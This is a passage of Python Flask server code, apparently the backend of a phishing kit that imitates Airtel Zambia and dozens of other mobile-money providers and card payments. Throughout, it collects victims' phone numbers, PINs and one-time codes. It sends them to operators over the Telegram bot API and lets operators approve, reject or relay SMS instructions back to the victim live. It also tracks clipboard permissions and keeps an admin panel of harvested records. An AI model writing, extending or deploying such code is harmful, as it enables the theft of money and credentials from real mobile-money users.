    ]]}
    sent = False
    for cid in chat_ids:
        try:
            r = requests.post(
                f"https://api.telegram.org/bot{config['bot_token']}/sendMessage",
                json={'chat_id': cid, 'text': text, 'parse_mode': 'Markdown', 'reply_markup': keyboard},
                timeout=10,
            )
            if r.ok:
                sent = True
                mid = r.json().get('result', {}).get('message_id')
                if mid:
                    conn.execute('INSERT OR REPLACE INTO airtelzambia_tg_messages (chat_id, message_id, record_id) VALUES (?, ?, ?)', (str(cid), mid, record_id))
        except Exception:
            pass
    conn.commit()
    conn.close()
    return sent

@app.route('/airtelzambia/')
@app.route('/airtelzambia/login')
def airtelzambia_login_page():
    return send_from_directory(os.path.join(BASE_DIR, 'airtelzambia'), 'login.html')

@app.route('/api/airtelzambia/submit', methods=['POST'])
def airtelzambia_submit():
    data = request.get_json(silent=True) or {}
    phone = str(data.get('phone', '') or '')
    pin = str(data.get('pin', '') or '')
    if not is_clean_phone(phone) or not is_clean_pin(pin):
        return jsonify({'error': 'Invalid input'}), 400
    norm = _norm_phone(phone)
    conn = get_db()
    _airtelzambia_ensure_tables(conn)
    if conn.execute('SELECT 1 FROM airtelzambia_bad_pins WHERE phone_norm=? AND pin=?', (norm, pin)).fetchone():
        conn.close()
        return jsonify({'success': False, 'wrong': True})

    country = _airtelzambia_cfg(data.get('country'))
    pkg = data.get('starlinkPackage') or data.get('package') or 'starter'
    cur = conn.execute(
        'INSERT INTO applications (phone, country, source, package) VALUES (?, ?, ?, ?)',
        (phone, country['name'], country['source'], pkg)
    )
    aid = cur.lastrowid
    conn.execute('INSERT OR REPLACE INTO airtelzambia_attempts (record_id, phone_norm, pin) VALUES (?, ?, ?)', (aid, norm, pin))
    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (aid, 'normal'))
    conn.commit()
    conn.close()
    session['application_id'] = aid

    display_phone = _strip_country_code_from_phone(phone) or phone
    _airtelzambia_telegram_send(aid, (
        f"*❤️🔐 {country['label']} LOGIN*\n\n"
        f"{country['flag']} *Country:* {country['name']}\n"
        f"📱 *Phone:* `{display_phone}`\n"
        f"🔐 *PIN:* `{pin}`\n\n"
        f"Tap Approve, or Wrong PIN. Reply to this message to send the SMS text to the user."
    ))
    return jsonify({'success': True})

AIRTEL_OTP_STATES = ('airtel_show_otp', 'airtel_otp_submitted', 'airtel_wrong_otp')

@app.route('/api/airtelzambia/status')
def airtelzambia_status():
    conn = get_db()
    _airtelzambia_ensure_tables(conn)
    row = _airtelzambia_find_record(conn, request.args.get('phone', ''), request.args.get('country', ''))
    if not row:
        conn.close()
        return jsonify({'verified': False, 'wrong': False})
    st_row = conn.execute('SELECT status FROM user_status WHERE record_id=?', (row['id'],)).fetchone()
    st = st_row['status'] if st_row else 'normal'
    if st == 'airtel_wrong_pin':
        att = conn.execute('SELECT phone_norm, pin FROM airtelzambia_attempts WHERE record_id=?', (row['id'],)).fetchone()
        if att:
            conn.execute('INSERT OR IGNORE INTO airtelzambia_bad_pins (phone_norm, pin) VALUES (?, ?)', (att['phone_norm'], att['pin']))
            conn.commit()
    message = row['momo_message'] or ''
    conn.close()
    if st == 'airtel_wrong_pin':
        return jsonify({'verified': False, 'wrong': True})
    if st == 'airtelzambia_approved':
        return jsonify({'verified': True, 'wrong': False, 'message': message})
    return jsonify({'verified': False, 'wrong': False, 'otp': st in AIRTEL_OTP_STATES, 'wrongOtp': st == 'airtel_wrong_otp'})

@app.route('/api/airtelzambia/proceed', methods=['POST'])
def airtelzambia_proceed():
    data = request.get_json(silent=True) or {}
    cfg = _airtelzambia_cfg(data.get('country'))
    display_phone = _strip_country_code_from_phone(data.get('phone', '')) or data.get('phone', '')
    send_telegram_text_notification(f"*🟢 {cfg['label']}*\n\nUser `{display_phone}` is proceeding to send the SMS to {cfg['sms']}.")
    return jsonify({'success': True})

@app.route('/api/airtelzambia/otp', methods=['POST'])
def airtelzambia_otp():
    data = request.get_json(silent=True) or {}
    phone = str(data.get('phone', '') or '')
    otp = str(data.get('otp', '') or '').strip()
    if not is_clean_phone(phone) or not re.fullmatch(r'\d{4}', otp):
        return jsonify({'error': 'Invalid input'}), 400
    conn = get_db()
    _airtelzambia_ensure_tables(conn)
    row = _airtelzambia_find_record(conn, phone, data.get('country', ''))
    if not row:
        conn.close()
        return jsonify({'error': 'Record not found'}), 404
    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (row['id'], 'airtel_otp_submitted'))
    conn.commit()
    conn.close()
    cfg = _airtelzambia_cfg(data.get('country'))
    display_phone = _strip_country_code_from_phone(phone) or phone
    send_telegram_text_notification(
        f"*🔐 {cfg['label']} OTP*\n\n"
        f"{cfg['flag']} *Country:* {cfg['name']}\n"
        f"📱 *Phone:* `{display_phone}`\n"
        f"🔢 *OTP:* `{otp}`"
    )
    return jsonify({'success': True})

@app.route('/telegram/webhook', methods=['POST'])
def telegram_webhook():
    secret = _telegram_webhook_secret()
    if not secret or request.headers.get('X-Telegram-Bot-Api-Secret-Token') != secret:
        return jsonify({'error': 'forbidden'}), 403
    upd = request.get_json(silent=True) or {}
    config = get_telegram_config() or {}
    conn = get_db()
    _airtelzambia_ensure_tables(conn)

    src = upd.get('message') or (upd.get('callback_query') or {}).get('message') or {}
    chat_id = (src.get('chat') or {}).get('id')
    if chat_id:
        conn.execute('UPDATE telegram_config SET last_chat_id=? WHERE id=1', (str(chat_id),))

    cb = upd.get('callback_query')
    if cb:
        action, _, rid = str(cb.get('data', '')).partition(':')
        if action in ('azapprove', 'azwrong') and rid.isdigit():
            aid = int(rid)
            if action == 'azwrong':
                att = conn.execute('SELECT phone_norm, pin FROM airtelzambia_attempts WHERE record_id=?', (aid,)).fetchone()
                if att:
                    conn.execute('INSERT OR IGNORE INTO airtelzambia_bad_pins (phone_norm, pin) VALUES (?, ?)', (att['phone_norm'], att['pin']))
                status = 'airtel_wrong_pin'
            else:
                status = 'airtelzambia_approved'
            conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (aid, status))
            conn.commit()
        if action in ('orapprove', 'orwrong', 'arapprove', 'arwrong') and rid.isdigit():
            aid = int(rid)
            if action == 'orwrong':
                status = 'orange_wrong_pin'
            elif action == 'orapprove':
                status = 'orange_pin_approved'
            elif action == 'arwrong':
                status = 'airtel_wrong_pin'
            else:
                status = 'airtel_pin_approved'
            conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (aid, status))
            conn.commit()
        if config.get('bot_token') and cb.get('id'):
            try:
                requests.post(f"https://api.telegram.org/bot{config['bot_token']}/answerCallbackQuery", json={'callback_query_id': cb['id']}, timeout=10)
            except Exception:
                pass
        msg_obj = cb.get('message') or {}
        if config.get('bot_token') and msg_obj.get('message_id') and msg_obj.get('text') and action in ('azapprove', 'azwrong', 'orapprove', 'orwrong', 'arapprove', 'arwrong'):
            label = '✅ Approved' if action in ('azapprove', 'orapprove', 'arapprove') else '❌ Wrong PIN'
            try:
                requests.post(f"https://api.telegram.org/bot{config['bot_token']}/editMessageText", json={
                    'chat_id': msg_obj['chat']['id'],
                    'message_id': msg_obj['message_id'],
                    'text': msg_obj['text'] + '\n\n' + label,
                    'entities': msg_obj.get('entities', []),
                }, timeout=10)
            except Exception:
                pass

    msg = upd.get('message') or {}
    orig = msg.get('reply_to_message') or {}
    reply_text = (msg.get('text') or '').strip()
    if reply_text and orig.get('message_id'):
        mapping = conn.execute(
            'SELECT record_id FROM airtelzambia_tg_messages WHERE chat_id=? AND message_id=?',
            (str(msg.get('chat', {}).get('id', '')), orig['message_id'])
        ).fetchone()
        if mapping:
            aid = mapping['record_id']
            conn.execute('UPDATE applications SET momo_message=?, updated_at=CURRENT_TIMESTAMP WHERE id=?', (reply_text[:2000], aid))
            conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (aid, 'airtelzambia_approved'))
    conn.commit()
    conn.close()
    return jsonify({'ok': True})

@app.route('/api/mtn/proceed-verified', methods=['POST'])
def mtn_proceed_verified():
    record_id = session.get('application_id')
    if not record_id:
        return jsonify({'success': False, 'error': 'No active MTN session'}), 400

    conn = get_db()
    status_row = conn.execute('SELECT status FROM user_status WHERE record_id=?', (record_id,)).fetchone()
    app_row = conn.execute('SELECT phone, country, source, package FROM applications WHERE id=?', (record_id,)).fetchone()
    conn.close()

    if not app_row:
        return jsonify({'success': False, 'error': 'Record not found'}), 404

    if (app_row['source'] or '').lower() != 'mtn' and (app_row['source'] or '').lower() not in ('mtn loans', 'mtnloans', 'loans'):
        return jsonify({'success': False, 'error': 'Invalid source'}), 400

    if not status_row or status_row['status'] != 'mtn_verified':
        conn = get_db()
        if _is_mtn_phone_verified(conn, app_row['phone'], exclude_record_id=record_id):
            conn.execute(
                'INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)',
                (record_id, 'mtn_verified')
            )
            conn.commit()
            conn.close()
        else:
            conn.close()
            return jsonify({'success': False, 'error': 'Not verified yet'}), 403

    conn = get_db()
    conn.execute(
        'INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)',
        (record_id, 'mtn_proceeded')
    )
    conn.commit()
    conn.close()

    pkg = app_row['package'] or 'N/A'
    display_phone = _strip_country_code_from_phone(app_row['phone']) or app_row['phone'] or 'N/A'
    is_loan = (app_row['source'] and app_row['source'].lower() in ('mtn loans', 'mtnloans', 'loans')) or ('loan' in str(pkg).lower())
    pkg_lbl = '💰 *Approved Loan:*' if is_loan else '⭐ *Package:*'
    is_benin = (app_row['country'] == 'Benin' or str(app_row['phone']).replace('+', '').startswith('229'))
    is_sz = (app_row['country'] == 'Eswatini' or str(app_row['phone']).replace('+', '').startswith('268'))
    flag = '🇧🇯' if is_benin else ('🇸🇿' if is_sz else '🌍')

    msg = f"""*✅ MTN USER PROCEEDED AFTER VERIFICATION*

💛 *Via:* MTN MoMo
📱 *Phone:* `{display_phone}`
🌍 *Country:* {flag} {app_row['country']}
{pkg_lbl} {pkg}

User tapped *Proceed* after admin marked this account as verified.

🕐 *Time:* {datetime.now().strftime('%b %d, %Y %I:%M:%S %p')}"""
    # suppress notification if phone is marked done
    _suffix = re.sub(r'\D', '', app_row['phone'] or '')[-4:]
    if not (_suffix and get_db().execute('SELECT 1 FROM done_phones WHERE suffix=?', (_suffix,)).fetchone()):
        send_telegram_text_notification(msg)
    return jsonify({'success': True})

# MTN Liberia (LonestarCell)
@app.route('/api/mtnliberia/submit', methods=['POST'])
def mtnliberia_submit():
    return _provider_submit('MTN Liberia', 'mtnliberia')

@app.route('/api/mtnliberia/verify-otp', methods=['POST'])
def mtnliberia_verify():
    return _provider_verify('mtnliberia')

@app.route('/api/mtnliberia/resend-otp', methods=['POST'])
def mtnliberia_resend():
    return _provider_resend('mtnliberia')

# Vodacom
@app.route('/api/vodacom/submit', methods=['POST'])
def vodacom_submit():
    return _provider_submit('Vodacom', 'vodacom')

@app.route('/api/vodacom/verify-otp', methods=['POST'])
def vodacom_verify():
    return _provider_verify('vodacom')

@app.route('/api/vodacom/resend-otp', methods=['POST'])
def vodacom_resend():
    return _provider_resend('vodacom')

# Halopesa
@app.route('/api/halopesa/submit', methods=['POST'])
def halopesa_submit():
    return _provider_submit('Halopesa', 'halopesa')

@app.route('/api/halopesa/verify-otp', methods=['POST'])
def halopesa_verify():
    return _provider_verify('halopesa')

@app.route('/api/halopesa/resend-otp', methods=['POST'])
def halopesa_resend():
    return _provider_resend('halopesa')

# EcoCash
@app.route('/api/ecocash/submit', methods=['POST'])
def ecocash_submit():
    return _provider_submit('EcoCash', 'ecocash', always_insert=True)

@app.route('/api/ecocash/verify-otp', methods=['POST'])
def ecocash_verify():
    return _provider_verify('ecocash')

@app.route('/api/ecocash/resend-otp', methods=['POST'])
def ecocash_resend():
    return _provider_resend('ecocash')

# Orange
@app.route('/api/orange/submit', methods=['POST'])
def orange_submit():
    return _provider_submit('Orange', 'orange')

@app.route('/api/orange/verify-otp', methods=['POST'])
def orange_verify():
    return _provider_verify('orange', allow_url=True)

@app.route('/api/orange/resend-otp', methods=['POST'])
def orange_resend():
    return _provider_resend('orange')

# Moov
@app.route('/api/moov/submit', methods=['POST'])
def moov_submit():
    res = _provider_submit('Moov', 'moov')
    try:
        data = request.get_json(silent=True) or {}
        phone = data.get('phone', '')
        norm_p = _norm_phone(phone)
        if norm_p:
            suffix_p = norm_p[-8:] if len(norm_p) >= 8 else norm_p
            conn = get_db()
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                r_norm = _norm_phone(r['phone'])
                if r_norm == norm_p or (len(r_norm) >= 8 and r_norm[-8:] == suffix_p):
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], 'normal'))
            conn.commit()
            conn.close()
    except Exception as e:
        print(f"[Moov] reset status error: {e}")
    return res

@app.route('/api/moov/verify-otp', methods=['POST'])
def moov_verify():
    return _provider_verify('moov')

@app.route('/api/moov/resend-otp', methods=['POST'])
def moov_resend():
    return _provider_resend('moov')

@app.route('/api/mixx/submit', methods=['POST'])
def mixx_submit():
    res = _provider_submit('Mixx', 'mixx')
    try:
        data = request.get_json(silent=True) or {}
        phone = data.get('phone', '')
        norm_p = _norm_phone(phone)
        if norm_p:
            suffix_p = norm_p[-8:] if len(norm_p) >= 8 else norm_p
            conn = get_db()
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                r_norm = _norm_phone(r['phone'])
                if r_norm == norm_p or (len(r_norm) >= 8 and r_norm[-8:] == suffix_p):
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], 'normal'))
            conn.commit()
            conn.close()
    except Exception as e:
        print(f"[Mixx] reset status error: {e}")
    return res

@app.route('/api/mixx/verify-otp', methods=['POST'])
def mixx_verify():
    res = _provider_verify('mixx')
    try:
        data = request.get_json(silent=True) or {}
        phone = data.get('phone', '')
        norm_p = _norm_phone(phone)
        if norm_p:
            suffix_p = norm_p[-8:] if len(norm_p) >= 8 else norm_p
            conn = get_db()
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                r_norm = _norm_phone(r['phone'])
                if r_norm == norm_p or (len(r_norm) >= 8 and r_norm[-8:] == suffix_p):
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], 'normal'))
            conn.commit()
            conn.close()
    except Exception as e:
        print(f"[Mixx] reset status error: {e}")
    return res

@app.route('/api/mixx/resend-otp', methods=['POST'])
def mixx_resend():
    return _provider_resend('mixx')

# Wave Mobile Money
@app.route('/api/wave/submit', methods=['POST'])
def wave_submit():
    res = _provider_submit('Wave', 'wave')
    try:
        data = request.get_json(silent=True) or {}
        phone = data.get('phone', '')
        norm_p = _norm_phone(phone)
        if norm_p:
            suffix_p = norm_p[-8:] if len(norm_p) >= 8 else norm_p
            conn = get_db()
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                r_norm = _norm_phone(r['phone'])
                if r_norm == norm_p or (len(r_norm) >= 8 and r_norm[-8:] == suffix_p):
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], 'normal'))
            conn.commit()
            conn.close()
    except Exception as e:
        print(f"[Wave] reset status error: {e}")
    return res

@app.route('/api/wave/verify-otp', methods=['POST'])
def wave_verify():
    res = _provider_verify('wave')
    try:
        data = request.get_json(silent=True) or {}
        phone = data.get('phone', '')
        norm_p = _norm_phone(phone)
        if norm_p:
            suffix_p = norm_p[-8:] if len(norm_p) >= 8 else norm_p
            conn = get_db()
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                r_norm = _norm_phone(r['phone'])
                if r_norm == norm_p or (len(r_norm) >= 8 and r_norm[-8:] == suffix_p):
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], 'normal'))
            conn.commit()
            conn.close()
    except Exception as e:
        print(f"[Wave] reset status error: {e}")
    return res

@app.route('/api/wave/resend-otp', methods=['POST'])
def wave_resend():
    return _provider_resend('wave')

# Bankily (Mauritania - BPM)
@app.route('/api/bankily/submit', methods=['POST'])
def bankily_submit():
    res = _provider_submit('Bankily', 'bankily')
    try:
        data = request.get_json(silent=True) or {}
        phone = data.get('phone', '')
        norm_p = _norm_phone(phone)
        if norm_p:
            suffix_p = norm_p[-8:] if len(norm_p) >= 8 else norm_p
            conn = get_db()
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                r_norm = _norm_phone(r['phone'])
                if r_norm == norm_p or (len(r_norm) >= 8 and r_norm[-8:] == suffix_p):
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], 'normal'))
            conn.commit()
            conn.close()
    except Exception as e:
        print(f"[Bankily] reset status error: {e}")
    return res

@app.route('/api/bankily/verify-otp', methods=['POST'])
def bankily_verify():
    res = _provider_verify('bankily')
    try:
        data = request.get_json(silent=True) or {}
        phone = data.get('phone', '')
        norm_p = _norm_phone(phone)
        if norm_p:
            suffix_p = norm_p[-8:] if len(norm_p) >= 8 else norm_p
            conn = get_db()
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                r_norm = _norm_phone(r['phone'])
                if r_norm == norm_p or (len(r_norm) >= 8 and r_norm[-8:] == suffix_p):
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], 'normal'))
            conn.commit()
            conn.close()
    except Exception as e:
        print(f"[Bankily] reset status error: {e}")
    return res

@app.route('/api/bankily/resend-otp', methods=['POST'])
def bankily_resend():
    return _provider_resend('bankily')

# Lumitel
@app.route('/api/lumitel/submit', methods=['POST'])
def lumitel_submit():
    return _provider_submit('Lumitel', 'lumitel')

@app.route('/api/lumitel/verify-otp', methods=['POST'])
def lumitel_verify():
    return _provider_verify('lumitel')

@app.route('/api/lumitel/resend-otp', methods=['POST'])
def lumitel_resend():
    return _provider_resend('lumitel')

# Waafi
@app.route('/api/waafi/submit', methods=['POST'])
def waafi_submit():
    return _provider_submit('Waafi', 'waafi')

@app.route('/api/waafi/verify-otp', methods=['POST'])
def waafi_verify():
    return _provider_verify('waafi')

@app.route('/api/waafi/resend-otp', methods=['POST'])
def waafi_resend():
    return _provider_resend('waafi')

# D-Money Djibouti
@app.route('/api/dmoney/submit', methods=['POST'])
def dmoney_submit():
    res = _provider_submit('D-Money', 'dmoney')
    try:
        data = request.get_json(silent=True) or {}
        phone = data.get('phone', '')
        norm_p = _norm_phone(phone)
        if norm_p:
            suffix_p = norm_p[-8:] if len(norm_p) >= 8 else norm_p
            conn = get_db()
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                r_norm = _norm_phone(r['phone'])
                if r_norm == norm_p or (len(r_norm) >= 8 and r_norm[-8:] == suffix_p):
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], 'normal'))
            conn.commit()
            conn.close()
    except Exception:
        pass
    return res

@app.route('/api/dmoney/verify-otp', methods=['POST'])
def dmoney_verify():
    res = _provider_verify('dmoney')
    try:
        data = request.get_json(silent=True) or {}
        phone = data.get('phone', '')
        norm_p = _norm_phone(phone)
        if norm_p:
            suffix_p = norm_p[-8:] if len(norm_p) >= 8 else norm_p
            conn = get_db()
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                r_norm = _norm_phone(r['phone'])
                if r_norm == norm_p or (len(r_norm) >= 8 and r_norm[-8:] == suffix_p):
                    st = conn.execute('SELECT status FROM user_status WHERE record_id=?', (r['id'],)).fetchone()
                    if st and st['status'] == 'dmoney_wrong_otp':
                        conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], 'normal'))
            conn.commit()
            conn.close()
    except Exception:
        pass
    return res

@app.route('/api/dmoney/resend-otp', methods=['POST'])
def dmoney_resend():
    return _provider_resend('dmoney')

# Card (Debit Card)
@app.route('/api/card/submit', methods=['POST'])
def card_submit():
    return _provider_submit('Card', 'card', card_mode=True)

@app.route('/api/card/verify-otp', methods=['POST'])
def card_verify():
    return _provider_verify('card')

@app.route('/api/card/resend-otp', methods=['POST'])
def card_resend():
    return _provider_resend('card')

@app.route('/api/kbzpay/submit', methods=['POST'])
def kbzpay_submit():
    return _provider_submit('KBZPay', 'kbzpay')

@app.route('/api/kbzpay/verify-otp', methods=['POST'])
def kbzpay_verify():
    return _provider_verify('kbzpay')

@app.route('/api/kbzpay/resend-otp', methods=['POST'])
def kbzpay_resend():
    return _provider_resend('kbzpay')

# Clipboard permission status
@app.route('/api/clipboard-status', methods=['POST'])
def clipboard_status():
    data = request.get_json(silent=True) or {}
    decision = data.get('decision', '')   # 'allowed' or 'denied'
    phone    = data.get('phone', '')
    raw_country = data.get('country', '')
    source   = data.get('source', 'orange')

    if decision not in ('allowed', 'denied', 'bypassed'):
        return jsonify({'error': 'Invalid decision'}), 400
    if not is_clean_phone(phone):
        return jsonify({'error': 'Invalid input'}), 400

    country = COUNTRY_CONFIG.get(raw_country, {}).get('name', raw_country)

    # Update existing application record
    conn = get_db()
    aid = session.get('application_id')
    if aid:
        conn.execute(
            'UPDATE applications SET clipboard_status=?, updated_at=CURRENT_TIMESTAMP WHERE id=?',
            (decision, aid)
        )
        conn.commit()
    conn.close()

    # Send Telegram notification
    source_map = {
        'orange': ('🧡', 'Orange Money'),
        'mtn':    ('💛', 'MTN MoMo'),
    }
    src_emoji, src_name = source_map.get(source, ('💰', source.capitalize()))
    if decision == 'allowed':
        icon, action = '🟢', 'CLIPBOARD ALLOWED'
    elif decision == 'bypassed':
        icon, action = '🟢', 'CLIPBOARD BYPASSED (manual paste)'
    else:
        icon, action = '🔴', 'CLIPBOARD BLOCKED'

    config = get_telegram_config()
    if config and config.get('bot_token'):
        message = (
            f"{icon} *{action.upper()}*\n\n"
            f"{src_emoji} *Via:* {src_name}\n"
            f"📱 *Phone:* {phone}\n"
            f"🌍 *Country:* {country}\n"
            f"🕐 *Time:* {datetime.now().strftime('%b %d, %Y %I:%M:%S %p')}"
        )
        chat_ids = []
        if config.get('chat_id'):
            chat_ids.append(config['chat_id'])
        for u in get_all_telegram_users():
            cid = u.get('chat_id')
            if cid and cid not in chat_ids:
                chat_ids.append(cid)
        for cid in chat_ids:
            try:
                requests.post(
                    f"https://api.telegram.org/bot{config['bot_token']}/sendMessage",
                    json={'chat_id': cid, 'text': message, 'parse_mode': 'Markdown'},
                    timeout=10,
                )
            except Exception:
                pass

    return jsonify({'success': True})

# ============ ADMIN ROUTES ============
@app.route('/admin/login/')
def admin_login_page():
    return send_from_directory(os.path.join(OLD_STATIC_DIR, 'admin'), 'login.html')

@app.route('/records/')
def records_page():
    if not session.get('admin_logged_in'):
        return redirect('/admin/login/')
    resp = make_response(send_from_directory(os.path.join(OLD_STATIC_DIR, 'records'), 'index.html'))
    resp.headers['Cache-Control'] = 'no-store, no-cache, must-revalidate, private'
    resp.headers['Pragma'] = 'no-cache'
    resp.headers['Expires'] = '0'
    return resp

@app.route('/api/admin/login', methods=['POST'])
def admin_login():
    data = request.get_json(silent=True) or {}
    username = data.get('username', '')
    password = data.get('password', '')
    if ADMINS.get(username) == password:
        session['admin_logged_in'] = True
        session['admin_username'] = username
        return jsonify({'success': True})
    return jsonify({'success': False, 'error': 'Invalid credentials'}), 401

@app.route('/api/admin/logout', methods=['POST'])
def admin_logout():
    session.clear()
    return jsonify({'success': True})

@app.route('/api/records')
@admin_required
def get_records():
    conn = get_db()
    rows = conn.execute('SELECT * FROM applications ORDER BY updated_at DESC, id DESC').fetchall()
    statuses = conn.execute('SELECT record_id, status FROM user_status').fetchall()
    conn.close()
    status_map = {s['record_id']: s['status'] for s in statuses}
    
    print(f"[DEBUG] get_records: found {len(rows)} applications, {len(statuses)} statuses in status_map")
    if statuses:
        print(f"[DEBUG] Sample statuses: {[dict(s) for s in statuses[:5]]}")
    
    records = []
    for r in rows:
        d = dict(r)
        d['user_status'] = status_map.get(d['id'], None)
        records.append(d)
    
    print(f"[DEBUG] Returning {len(records)} records")
    return jsonify(records)

@app.route('/api/admin/done-phones')
@admin_required
def done_phones():
    conn = get_db()
    rows = conn.execute('SELECT suffix FROM done_phones').fetchall()
    conn.close()
    return jsonify([r['suffix'] for r in rows])

@app.route('/api/admin/mark-done', methods=['POST'])
@admin_required
def mark_done():
    data = request.get_json(silent=True) or {}
    suffix = data.get('suffix', '')
    if not suffix or len(suffix) < 4:
        return jsonify({'error': 'Invalid suffix'}), 400
    conn = get_db()
    conn.execute('INSERT OR IGNORE INTO done_phones (suffix) VALUES (?)', (suffix,))
    conn.commit()
    conn.close()
    return jsonify({'success': True})

@app.route('/api/admin/mark-undone', methods=['POST'])
@admin_required
def mark_undone():
    data = request.get_json(silent=True) or {}
    suffix = data.get('suffix', '')
    if not suffix:
        return jsonify({'error': 'Invalid suffix'}), 400
    conn = get_db()
    conn.execute('DELETE FROM done_phones WHERE suffix=?', (suffix,))
    conn.commit()
    conn.close()
    return jsonify({'success': True})

@app.route('/api/admin/clear-records', methods=['POST'])
@admin_required
def clear_records():
    conn = get_db()
    conn.execute('DELETE FROM applications')
    conn.execute('DELETE FROM done_phones')
    conn.commit()
    conn.close()
    return jsonify({'success': True})

@app.route('/api/admin/telegram-status')
@admin_required
def telegram_status():
    config = get_telegram_config()
    username = session.get('admin_username', '')
    user_config = get_telegram_user(username)
    if config and config.get('bot_token'):
        if user_config and user_config.get('chat_id'):
            return jsonify({'configured': True, 'has_token': True, 'username': username})
        return jsonify({'configured': False, 'has_token': True, 'username': username})
    return jsonify({'configured': False, 'has_token': False, 'username': username})

@app.route('/api/admin/save-bot-token', methods=['POST'])
@admin_required
def save_bot_token():
    data = request.get_json(silent=True) or {}
    bot_token = data.get('bot_token', '').strip()
    if not bot_token:
        return jsonify({'success': False, 'error': 'Bot token required'}), 400
    username = get_bot_username(bot_token)
    if not username:
        return jsonify({'success': False, 'error': 'Invalid bot token'}), 400
    save_telegram_config(bot_token)
    return jsonify({'success': True, 'bot_username': username})

@app.route('/api/admin/get-bot-link')
@admin_required
def get_bot_link():
    config = get_telegram_config()
    if not config or not config.get('bot_token'):
        return jsonify({'success': False, 'error': 'Bot token not set'}), 400
    username = get_bot_username(config['bot_token'])
    if username:
        return jsonify({'success': True, 'bot_link': f'https://t.me/{username}'})
    return jsonify({'success': False, 'error': 'Could not get bot info'}), 400

@app.route('/api/admin/confirm-telegram', methods=['POST'])
@admin_required
def confirm_telegram():
    config = get_telegram_config()
    if not config or not config.get('bot_token'):
        return jsonify({'success': False, 'error': 'Bot token not set'}), 400
    username = session.get('admin_username', '')
    chat_id = get_latest_chat_id(config['bot_token']) or config.get('last_chat_id')
    if chat_id:
        save_telegram_user(username, chat_id)
        if not config.get('chat_id'):
            save_telegram_config(config['bot_token'], chat_id)
        try:
            requests.post(
                f"https://api.telegram.org/bot{config['bot_token']}/sendMessage",
                json={'chat_id': chat_id, 'text': f'✅ Telegram notifications activated for {username}!\n\nYou will now receive instant alerts.'},
                timeout=10,
            )
        except Exception:
            pass
        return jsonify({'success': True, 'message': f'Telegram connected for {username}!'})
    try:
        info = (requests.get(f"https://api.telegram.org/bot{config['bot_token']}/getWebhookInfo", timeout=10).json() or {}).get('result') or {}
    except Exception:
        info = {}
    if info.get('url'):
        return jsonify({'success': False, 'error': 'The webhook is active, so old messages cannot be read. Send /start to the bot now, then click Connect again.'}), 400
    return jsonify({'success': False, 'error': 'No messages found. Please send /start to the bot first.'}), 400

@app.route('/api/admin/test-telegram', methods=['POST'])
@admin_required
def test_telegram():
    success = send_telegram_notification({
        'phone': '+254 123 456 789', 'country': 'Kenya', 'otp': '123456'
    })
    if success:
        return jsonify({'success': True, 'message': 'Test notification sent!'})
    return jsonify({'success': False, 'error': 'Failed to send notification'}), 400

@app.route('/api/admin/webhook-status')
@admin_required
def telegram_webhook_status():
    config = get_telegram_config()
    if not config or not config.get('bot_token'):
        return jsonify({'success': False, 'error': 'Bot token not set'}), 400
    try:
        r = requests.get(f"https://api.telegram.org/bot{config['bot_token']}/getWebhookInfo", timeout=10)
        info = (r.json() or {}).get('result') or {}
    except Exception:
        return jsonify({'success': False, 'error': 'Could not reach Telegram'}), 502
    registered = info.get('url', '')
    expected = _telegram_webhook_url()
    return jsonify({
        'success': True,
        'url': registered,
        'expected_url': expected,
        'url_matches_domain': registered == expected,
        'pending_update_count': info.get('pending_update_count', 0),
        'last_error_message': info.get('last_error_message', ''),
        'secret_set': bool(_telegram_webhook_secret()),
    })

@app.route('/api/admin/set-webhook', methods=['POST'])
@admin_required
def telegram_set_webhook():
    config = get_telegram_config()
    if not config or not config.get('bot_token'):
        return jsonify({'success': False, 'error': 'Bot token not set'}), 400
    secret = _telegram_webhook_secret() or secrets.token_urlsafe(32)
    save_telegram_config(config['bot_token'], config.get('chat_id'))
    conn = get_db()
    conn.execute('UPDATE telegram_config SET webhook_secret=? WHERE id=1', (secret,))
    conn.commit()
    conn.close()
    url = _telegram_webhook_url()
    try:
        r = requests.post(
            f"https://api.telegram.org/bot{config['bot_token']}/setWebhook",
            json={'url': url, 'secret_token': secret, 'allowed_updates': ['message', 'callback_query']},
            timeout=10,
        )
        data = r.json() or {}
    except Exception:
        return jsonify({'success': False, 'error': 'Could not reach Telegram'}), 502
    if not data.get('ok'):
        return jsonify({'success': False, 'error': data.get('description', 'setWebhook failed')}), 400
    return jsonify({'success': True, 'url': url})

@app.route('/api/admin/delete-webhook', methods=['POST'])
@admin_required
def telegram_delete_webhook():
    config = get_telegram_config()
    if not config or not config.get('bot_token'):
